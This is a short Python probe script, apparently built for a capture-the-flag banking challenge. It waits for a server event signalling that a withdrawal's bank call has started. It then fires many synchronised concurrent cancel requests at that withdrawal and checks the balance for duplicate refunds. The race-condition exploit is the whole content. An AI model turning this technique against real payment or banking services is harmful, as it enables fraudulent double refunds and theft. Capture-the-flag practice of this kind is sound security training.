"""Netting Never Sleeps probe: SSE-triggered cancel during `processing`.

usage: py -3.13 probe.py <amount> <n_cancels> [delay_after_bank_call]
"""
import json, sys, threading, time, urllib.request

H = "https://netting.ctf.schlisa.org"
SID = open("session.txt").read().strip()


def req(method, path, body=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(H + path, data=data, method=method,
                               headers={"X-Session": SID, "Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(r, timeout=15) as resp:
            return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()


def log(*a):
    print(f"{time.time():.3f}", *a, flush=True)


events = []
bank_started = {}


def sse():
    r = urllib.request.Request(f"{H}/events?session={SID}", headers={"X-Session": SID})
    with urllib.request.urlopen(r, timeout=120) as resp:
        for line in resp:
            line = line.decode().strip()
            if line.startswith("data:"):
                ev = json.loads(line[5:])
                events.append(ev)
                log("SSE", ev)
                if ev["event"] == "bank_call_started":
                    bank_started.setdefault(ev["id"], threading.Event()).set()


def main():
    amount = float(sys.argv[1]); n = int(sys.argv[2])
    delay = float(sys.argv[3]) if len(sys.argv) > 3 else 0.0
    threading.Thread(target=sse, daemon=True).start()
    time.sleep(1)
    log("balance", req("GET", "/balance"))
    st, body = req("POST", "/withdraw", {"amount": amount}); log("withdraw", st, body)
    wid = json.loads(body)["id"]
    ev = bank_started.setdefault(wid, threading.Event())
    ev.wait(20)
    time.sleep(delay)
    barrier = threading.Barrier(n)
    res = []

    def c():
        barrier.wait()
        res.append(req("POST", f"/cancel/{wid}"))
    ts = [threading.Thread(target=c) for _ in range(n)]
    [t.start() for t in ts]; [t.join() for t in ts]
    for r in res: log("cancel", r)
    for _ in range(6):
        time.sleep(1)
        log("balance", req("GET", "/balance"), req("GET", f"/withdrawals/{wid}")[1])


main()
